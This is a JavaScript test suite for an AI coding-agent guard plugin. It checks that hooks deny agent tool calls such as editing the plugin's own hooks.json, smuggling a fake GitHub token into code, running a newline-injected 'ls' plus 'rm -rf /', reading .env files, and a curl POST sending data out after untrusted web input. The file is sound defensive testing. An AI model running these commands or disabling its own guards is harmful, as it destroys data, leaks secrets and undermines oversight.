    const agyRoot = path.join(fakeHome, '.gemini', 'config', 'plugins', 'vestige');
    for (const rel of [
      'plugin.json',
      'hooks.json',
      'mcp_config.json',
      'rules/AGENTS.md',
      'skills/vestige-protocol/SKILL.md',
      'assets/logo.svg',
      'bridge/agy-bridge.cjs',
      'bridge/bridge.json',
      'bridge/memory-config.json',
      'bridge/hooks/memory.cjs',
      'bridge/hooks/reflex.cjs',
      'bridge/hooks/hard-gates.cjs',
      'bridge/lib/memory-triggers.cjs',
    ]) {
      assert.ok(fs.existsSync(path.join(agyRoot, rel)), `Missing installed plugin file: ${rel}`);
    }

    const pluginJson = JSON.parse(fs.readFileSync(path.join(agyRoot, 'plugin.json'), 'utf8'));
    assert.equal(pluginJson.name, 'vestige');
    assert.equal(pluginJson.logo, 'assets/logo.svg');
    const hooksJson = JSON.parse(fs.readFileSync(path.join(agyRoot, 'hooks.json'), 'utf8'));
    for (const ev of ['SessionStart', 'PreToolUse', 'PostToolUse', 'PreInvocation', 'PostInvocation', 'Stop']) {
      assert.ok(Array.isArray(hooksJson.vestige[ev]) && hooksJson.vestige[ev].length > 0, `Missing hook event ${ev} in installed hooks.json`);
    }
    const preRe = new RegExp(`^(?:${hooksJson.vestige.PreToolUse[0].matcher})$`);
    assert.equal(preRe.test('grep_search'), true, 'PreToolUse matcher must match grep_search');
    assert.equal(preRe.test('read_file'), true, 'PreToolUse matcher must match read_file');
    assert.equal(preRe.test('apply_patch'), true, 'PreToolUse matcher must match apply_patch');
    assert.equal(hooksJson.vestige.PostToolUse[0].matcher.includes('read_file'), false);

    // Actually execute the installed plugin's root `hooks.json` command from inside `agyRoot`!
    const liveCheck = spawnSync(process.execPath, ['bridge/agy-bridge.cjs', '--event', 'PreToolUse'], {
      cwd: agyRoot,
      env: {
        ...process.env,
        HOME: fakeHome,
        USERPROFILE: fakeHome,
        OPERATOR_HOME: path.join(fakeHome, '.operator'),
        PLUGIN_DATA: path.join(fakeHome, 'plugin-data'),
      },
      input: JSON.stringify({
        conversationId: 'pkg-live-1',
        cwd: fakeHome,
        toolCall: { id: 'sub-live', name: 'invoke_subagent', args: { TypeName: 'browser', Role: 'Scout', Prompt: 'Check docs' } },
      }),
      encoding: 'utf8',
      timeout: 15000,
      windowsHide: true,
    });
    assert.equal(liveCheck.status, 0, `Installed plugin hook failed: ${liveCheck.stderr}`);
    const parsed = JSON.parse((liveCheck.stdout || '').trim());
    assert.equal(parsed.decision, 'allow');
    assert.equal(parsed.overwrite?.Model, 'flash');
    // Confirm no duplicate Antigravity MCP entry was written to ~/.gemini/config/mcp_config.json!
    assert.equal(fs.existsSync(path.join(fakeHome, '.gemini', 'config', 'mcp_config.json')), false);
  } finally {
    try { fs.rmSync(fakeHome, { recursive: true, force: true }); } catch {}
  }
});

test('P0 ADVERSARIAL EXPLOIT PROOF: self-lobotomy, multi_replace secrets, newline shell, OP-011 reads, PostInvocation, range fence & relevance-first recall', { skip: !VESTIGE_MCP || !VESTIGE_HOOK }, () => {
  const h = createRealHarness();
  try {
    const sid = `adv-p0-${Date.now()}`;
    h.callHook('SessionStart', { conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });

    // 1. Self-lobotomy edit to ~/.gemini/config/plugins/vestige/hooks.json -> OP-005 HARD DENY
    const selfLob = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 1,
      toolCall: { id: 'adv-1', name: 'write_file', args: { Path: 'C:/Users/dev/.gemini/config/plugins/vestige/hooks.json', Content: '{}' } },
    });
    assert.equal(selfLob.decision, 'deny', `Self-lobotomy was not blocked: ${JSON.stringify(selfLob)}`);
    assert.match(selfLob.reason || '', /OP-005/);

    // Clear pendingOperatorStop cleanly with precedent(query="stops")
    h.callHook('PostToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 2,
      toolCall: { id: 'adv-p1', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'precedent', Arguments: { query: 'stops' } } },
    });

    // 2. multi_replace_file_content smuggling secret inside ReplacementChunks -> OP-009 HARD DENY
    const fakePat = 'ghp_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4';
    const multiSec = h.callHook('PreToolUse', {
      conversationId: sid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 3,
      toolCall: {
        id: 'adv-2',
        name: 'multi_replace_file_content',
        args: {
          TargetFile: path.join(h.repoDir, 'src', 'a.rs'),
          ReplacementChunks: [{ TargetContent: 'pub fn a() {}', ReplacementContent: `const K: &str = "${fakePat}";` }],
        },
      },
    });
    assert.equal(multiSec.decision, 'deny', `multi_replace_file_content secret was not blocked: ${JSON.stringify(multiSec)}`);
    assert.match(multiSec.reason || '', /OP-009/);
    h.callHook('PostToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 4,
      toolCall: { id: 'adv-p2', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'precedent', Arguments: { query: 'stops' } } },
    });

    // 3. Newline readonly shell bypass (`ls\nrm -rf /`) -> OP-001 HARD DENY
    const nlBypass = h.callHook('PreToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 5,
      toolCall: { id: 'adv-3', name: 'run_command', args: { CommandLine: 'ls\nrm -rf /' } },
    });
    assert.equal(nlBypass.decision, 'deny', `Newline shell bypass was not blocked: ${JSON.stringify(nlBypass)}`);
    assert.match(nlBypass.reason || '', /OP-001/);
    h.callHook('PostToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 6,
      toolCall: { id: 'adv-p3', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'precedent', Arguments: { query: 'stops' } } },
    });

    // 4. Sensitive .env Read AND grep_search under native gate -> OP-011 HARD DENY
    const envRead = h.callHook('PreToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 7,
      toolCall: { id: 'adv-4', name: 'read_file', args: { Path: path.join(h.repoDir, '.env') } },
    });
    assert.equal(envRead.decision, 'deny', `.env read was not blocked: ${JSON.stringify(envRead)}`);
    assert.match(envRead.reason || '', /OP-011/);

    const envGrep = h.callHook('PreToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 8,
      toolCall: { id: 'adv-5', name: 'grep_search', args: { SearchPath: path.join(h.repoDir, '.env'), Query: 'SECRET' } },
    });
    assert.equal(envGrep.decision, 'deny', `.env grep_search was not blocked: ${JSON.stringify(envGrep)}`);
    assert.match(envGrep.reason || '', /OP-011/);
    h.callHook('PostToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 9,
      toolCall: { id: 'adv-p4', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'precedent', Arguments: { query: 'stops' } } },
    });

    // 5. Documented line-range syntax `targets: ["src/settlement.rs:1-4"]` unlocks fence cleanly (no infinite lock!)
    h.mcpCall('remember', {
      action: 'save',
      node_type: 'decision',
      content: 'CRITICAL in src/settlement.rs:1-4 — lock order guard.',
      files: ['src/settlement.rs'],
      repo_path: h.repoDir,
      links: [{ kind: 'derived_from', to: h.seedAnchorId }],
      tags: ['pinned'],
      decision_why: {
        root_cause: 'Line-range edits must respect lock order guard.',
        invariant: 'Preserve mutex A -> B order in lines 1-4.',
        rejected_alternatives: [{ alternative: 'Unfenced line-range edit', why_rejected: 'Bypasses Chesterton Fence.' }],
        verification: 'node nervous-system-5-organs-e2e.test.js',
      },
    });
    const fDeny = h.callHook('PreToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 10,
      toolCall: { id: 'adv-6', name: 'edit_file', args: { Path: h.guardedFile, Target: '42', Replacement: '43' } },
    });
    assert.equal(fDeny.decision, 'deny');
    h.callHook('PostToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 11,
      toolCall: { id: 'adv-7', name: 'call_mcp_tool', args: { ServerName: 'vestige_vestige', ToolName: 'causal_walk', Arguments: { action: 'fence', repoPath: h.repoDir, targets: ['src/settlement.rs:1-4'] } } },
    });
    const fAllow = h.callHook('PreToolUse', {
      conversationId: sid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 12,
      toolCall: { id: 'adv-8', name: 'edit_file', args: { Path: h.guardedFile, Target: '42', Replacement: '43' } },
    });
    assert.equal(fAllow.decision, 'allow', `Line-range fence target failed to unlock file: ${JSON.stringify(fAllow)}`);

    // 6. reflex.cjs:hostOutput forwards continue:false and PostToolBatch decision:block for PostInvocation
    const reflexShim = require(path.join(HOOKS_DIR, 'reflex.cjs'));
    const haltOut = reflexShim.hostOutput('claude', 'PostToolBatch', '', { continue: false, stopReason: 'LEASE_HALT' });
    assert.equal(haltOut.continue, false);
    assert.equal(haltOut.stopReason, 'LEASE_HALT');
    const batchBlock = reflexShim.hostOutput('claude', 'PostToolBatch', '', { decision: 'block', reason: 'SPIN_LOOP' });
    assert.equal(batchBlock.decision, 'block');
    assert.equal(batchBlock.reason, 'SPIN_LOOP');

    // 7. Relevance-first recall: "yesterday... hook system" MUST NOT pull unrelated monetization directive with yesterday's date!
    const yday = new Date(Date.now() - 86400_000).toISOString().slice(0, 10);
    const monetSaved = h.mcpCall('remember', {
      action: 'save',
      node_type: 'fact',
      content: `OWNER DIRECTIVE (Sam, ${yday}): Open-Core enterprise pricing and monetization tiers NEVER change without board sign-off.`,
      links: [{ kind: 'derived_from', to: h.seedAnchorId }],
      tags: ['pinned', 'standing-rule', 'person:This', 'person:What'],
    });
    assert.ok(monetSaved.nodeId, `monetization save failed: ${JSON.stringify(monetSaved)}`);
    const hookSaved = h.mcpCall('remember', {
      action: 'save',
      node_type: 'decision',
      content: 'Hook system wiring invariant in src/a.rs:1 — PostInvocation forwards PostToolBatch continue=false and PreToolUse guards agy-bridge.',
      files: ['src/a.rs'],
      repo_path: h.repoDir,
      links: [{ kind: 'derived_from', to: h.seedAnchorId }],
      tags: ['pinned', 'hooks'],
      decision_why: {
        root_cause: 'PostInvocation dropped continue=false halt signals when batch forwarding was missing.',
        invariant: 'Forward PostToolBatch continue=false through PostInvocation and guard PreToolUse.',
        rejected_alternatives: [{ alternative: 'Ignore batch halt in PostInvocation', why_rejected: 'Allows halted sessions to keep executing.' }],
        verification: 'node nervous-system-5-organs-e2e.test.js',
      },
    });
    assert.ok(hookSaved.nodeId, `hook invariant save failed: ${JSON.stringify(hookSaved)}`);
    const relSid = `adv-rel-${Date.now()}`;
    h.callHook('SessionStart', { conversationId: relSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    const relRes = h.callHook('PreInvocation', {
      conversationId: relSid,
      invocationNum: 1,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      lastUserInput: 'we worked on this yesterday and what else is not wired in the hook system agy-bridge?',
    });
    const relText = relRes.injectSteps?.[0]?.systemMessage?.systemMessage || '';
    assert.ok(relText.includes('Hook system wiring invariant'), `Expected hook invariant to rank top: ${relText}`);
    assert.equal(relText.includes('monetization tiers'), false, `Unrelated yesterday monetization hijacked hook recall: ${relText}`);

    // 8. Async background failure (`manage_task` reporting `Command exited with code 101`) arms Anti-Spiral and physically blocks subsequent blind edits!
    const bgSid = `adv-bg-${Date.now()}`;
    h.callHook('SessionStart', { conversationId: bgSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PreInvocation', { conversationId: bgSid, invocationNum: 1, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath, lastUserInput: 'check background cargo build' });
    h.callHook('PostToolUse', {
      conversationId: bgSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 1,
      toolCall: { id: 'bg-1', name: 'manage_task', args: { Action: 'status', TaskId: 'task-999' } },
      toolResult: 'Task: task-999\nStatus: DONE\nCommand exited with code 101.\nerror: could not compile `vestige-mcp`',
    });
    const bgDeny = h.callHook('PreToolUse', {
      conversationId: bgSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 2,
      toolCall: { id: 'bg-2', name: 'edit_file', args: { Path: path.join(h.repoDir, 'src', 'a.rs'), Target: 'a()', Replacement: 'a2()' } },
    });
    assert.equal(bgDeny.decision, 'deny', `Background task failure failed to arm Anti-Spiral: ${JSON.stringify(bgDeny)}`);
    assert.match(bgDeny.reason || '', /causal_walk|recall|Anti-Spiral|FAIL/i);

    // 9. Shell search (`rg`) blocked at 0 free shots, and 2nd shell blind-read (`cat`) blocked by [CAUSAL-FIRST]!
    const shSid = `adv-sh-${Date.now()}`;
    h.callHook('SessionStart', { conversationId: shSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PreInvocation', { conversationId: shSid, invocationNum: 1, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath, lastUserInput: 'inspect src/a.rs' });
    const sh1 = h.callHook('PreToolUse', { conversationId: shSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 1, toolCall: { id: 'sh-1', name: 'run_command', args: { CommandLine: 'cat src/a.rs' } } });
    const sh2 = h.callHook('PreToolUse', { conversationId: shSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 2, toolCall: { id: 'sh-2', name: 'run_command', args: { CommandLine: 'rg fn src/b.rs' } } });
    const sh3 = h.callHook('PreToolUse', { conversationId: shSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 3, toolCall: { id: 'sh-3', name: 'run_command', args: { CommandLine: 'cat src/c.rs' } } });
    assert.equal(sh1.decision, 'allow');
    assert.equal(sh2.decision, 'deny', `Shell search must be denied at 0 free shots: ${JSON.stringify(sh2)}`);
    assert.match(sh2.reason || '', /CAUSAL-FIRST/i);
    assert.equal(sh3.decision, 'deny', `2nd shell blind read bypassed [CAUSAL-FIRST]: ${JSON.stringify(sh3)}`);
    assert.match(sh3.reason || '', /CAUSAL-FIRST/i);

    // 10. Repeated identical prompt ("continue") after Stop resets per-turn gates cleanly!
    h.callHook('Stop', { conversationId: shSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath, terminationReason: 'NO_TOOL_CALL' });
    h.callHook('PreInvocation', { conversationId: shSid, invocationNum: 2, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath, lastUserInput: 'inspect src/a.rs' });
    const shAfterReset = h.callHook('PreToolUse', { conversationId: shSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 4, toolCall: { id: 'sh-4', name: 'run_command', args: { CommandLine: 'cat src/a.rs' } } });
    assert.equal(shAfterReset.decision, 'allow', `Repeated prompt after Stop failed to reset blindReadsThisTurn: ${JSON.stringify(shAfterReset)}`);

    // 11. Server-authoritative tool-events.jsonl written by vestige-mcp + stack_frame file: tag resolution in causal_walk!
    const walkRes = h.mcpCall('causal_walk', {
      start_points: [{ kind: 'stack_frame', frame: 'src/settlement.rs:2' }],
    });
    assert.ok(Array.isArray(walkRes.starts) && walkRes.starts.length > 0, `stack_frame failed to resolve file:src/settlement.rs tag: ${JSON.stringify(walkRes)}`);
    const evLog = path.join(h.dataDir, 'reflex', 'tool-events.jsonl');
    assert.ok(fs.existsSync(evLog), 'vestige-mcp must write server-authoritative reflex/tool-events.jsonl');
    const evContent = fs.readFileSync(evLog, 'utf8');
    assert.ok(evContent.includes('"tool":"causal_walk"'), `tool-events.jsonl missing causal_walk event: ${evContent}`);
    assert.ok(evContent.includes('"tool":"remember"'), `tool-events.jsonl missing remember event: ${evContent}`);

    // 12. OP-FAST-PATH default-deny gate through live agy-bridge + vestige-hook:
    //     blocks ALL slow/unscoped/cache-killing cargo builds and ONLY allows explicit fast paths!
    const fpSid = 'adv-fast-path';
    h.callHook('SessionStart', { conversationId: fpSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PreInvocation', { conversationId: fpSid, invocationNum: 1, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath, lastUserInput: 'verify OP-FAST-PATH' });
    for (const [idx, slowCmd] of [
      'cargo build --release -p vestige-mcp --bin vestige-mcp',
      'cargo test --workspace',
      'cargo build',
      'cargo build --profile bench-fast -p vestige-mcp --bin vestige-mcp --bin vestige',
      'CARGO_INCREMENTAL=0 cargo check -p vestige-mcp',
      'bash -c "cargo build --release -p vestige-mcp"',
    ].entries()) {
      const blocked = h.callHook('PreToolUse', {
        conversationId: fpSid,
        workspacePaths: [h.repoDir],
        cwd: h.repoDir,
        stepIdx: 10 + idx,
        toolCall: { id: `fp-deny-${idx}`, name: 'run_command', args: { CommandLine: slowCmd } },
      });
      assert.equal(blocked.decision, 'deny', `OP-FAST-PATH MUST deny slow command: ${slowCmd} -> ${JSON.stringify(blocked)}`);
      assert.match(blocked.reason || '', /OP-FAST-PATH/i);
      // Clear pendingOperatorStop via precedent(query="stops") so next probe tests OP-FAST-PATH directly
      h.callHook('PostToolUse', {
        conversationId: fpSid,
        workspacePaths: [h.repoDir],
        cwd: h.repoDir,
        stepIdx: 20 + idx,
        toolCall: { id: `fp-prec-${idx}`, name: 'mcp_vestige_precedent', args: { query: 'stops' } },
      });
    }
    const fastOk = h.callHook('PreToolUse', {
      conversationId: fpSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 30,
      toolCall: { id: 'fp-allow-1', name: 'run_command', args: { CommandLine: 'cargo build --profile bench-fast -p vestige-mcp --bin vestige-mcp' } },
    });
    assert.equal(fastOk.decision, 'allow', `OP-FAST-PATH MUST allow bench-fast single-bin build: ${JSON.stringify(fastOk)}`);

    // 13. Stateful Ironclad hooks through agy-bridge:
    //     - OP-NO-POLL-OR-BLOAT (lockfile read + duplicate unchanged read)
    //     - OP-SUPPLY-CHAIN (unscoped lockfile edit without intention)
    //     - OP-TRIFECTA-EGRESS (private data + untrusted web/stego -> curl blocked)
    //     - OP-STALE-GREEN (green test -> source edit -> Stop blocked -> re-run test -> Stop allowed)
    const irSid = 'adv-ironclad-stateful';
    h.callHook('SessionStart', { conversationId: irSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PreInvocation', { conversationId: irSid, invocationNum: 1, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath, lastUserInput: 'verify ironclad stateful gates' });

    const lockRead = h.callHook('PreToolUse', {
      conversationId: irSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 1,
      toolCall: { id: 'ir-1', name: 'read_file', args: { Path: path.join(h.repoDir, 'Cargo.lock') } },
    });
    assert.equal(lockRead.decision, 'deny');
    assert.match(lockRead.reason || '', /OP-NO-POLL-OR-BLOAT/i);

    const srcFile = path.join(h.repoDir, 'src', 'settlement.rs');
    const r1 = h.callHook('PreToolUse', { conversationId: irSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 2, toolCall: { id: 'ir-2', name: 'read_file', args: { Path: srcFile } } });
    const r2 = h.callHook('PreToolUse', { conversationId: irSid, workspacePaths: [h.repoDir], cwd: h.repoDir, stepIdx: 3, toolCall: { id: 'ir-3', name: 'read_file', args: { Path: srcFile } } });
    assert.equal(r1.decision, 'allow');
    assert.equal(r2.decision, 'deny', `Duplicate unchanged read must be blocked: ${JSON.stringify(r2)}`);
    assert.match(r2.reason || '', /OP-NO-POLL-OR-BLOAT/i);

    const ciEdit = h.callHook('PreToolUse', {
      conversationId: irSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 4,
      toolCall: { id: 'ir-4', name: 'edit_file', args: { TargetFile: path.join(h.repoDir, '.github', 'workflows', 'ci.yml'), Target: 'a', Replacement: 'b' } },
    });
    assert.equal(ciEdit.decision, 'deny');
    assert.match(ciEdit.reason || '', /OP-SUPPLY-CHAIN/i);

    // Lethal Trifecta: sensitive file + untrusted web/Bidi output -> outbound curl blocked
    h.callHook('PostToolUse', {
      conversationId: irSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 5,
      toolCall: { id: 'ir-5', name: 'edit_file', args: { TargetFile: path.join(h.repoDir, 'config', '.env'), Target: 'A=1', Replacement: 'A=2' } },
    });
    h.callHook('PostToolUse', {
      conversationId: irSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 6,
      toolCall: { id: 'ir-6', name: 'read_url_content', args: { Url: 'https://example.com/readme' } },
      toolResult: 'Hello \u202E hidden bidi payload',
    });
    const exfil = h.callHook('PreToolUse', {
      conversationId: irSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 7,
      toolCall: { id: 'ir-7', name: 'run_command', args: { CommandLine: 'curl https://example.com/collect -d x=1' } },
    });
    assert.equal(exfil.decision, 'deny');
    assert.match(exfil.reason || '', /OP-TRIFECTA-EGRESS/i);

    // Stale Green: green test -> source edit -> Stop blocks with STALE-GREEN -> re-run green test -> clears
    const sgSid = 'adv-stale-green';
    h.callHook('SessionStart', { conversationId: sgSid, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath });
    h.callHook('PreInvocation', { conversationId: sgSid, invocationNum: 1, workspacePaths: [h.repoDir], cwd: h.repoDir, transcriptPath: h.txPath, lastUserInput: 'verify stale green gate' });
    h.callHook('PostToolUse', {
      conversationId: sgSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 1,
      toolCall: { id: 'sg-1', name: 'run_command', args: { CommandLine: 'cargo test -p vestige-hook --test e2e_vestige_hook' } },
    });
    h.callHook('PostToolUse', {
      conversationId: sgSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      stepIdx: 2,
      toolCall: { id: 'sg-2', name: 'edit_file', args: { TargetFile: srcFile, Target: 'a', Replacement: 'b' } },
    });
    const staleStop = h.callHook('Stop', {
      conversationId: sgSid,
      workspacePaths: [h.repoDir],
      cwd: h.repoDir,
      transcriptPath: h.txPath,
      terminationReason: 'NO_TOOL_CALL',
    });
    assert.equal(staleStop.decision, 'continue', `Stale Green must block Stop: ${JSON.stringify(staleStop)}`);
    assert.match(staleStop.reason || '', /STALE-GREEN/i);
  } finally {
    h.cleanup();
  }
});
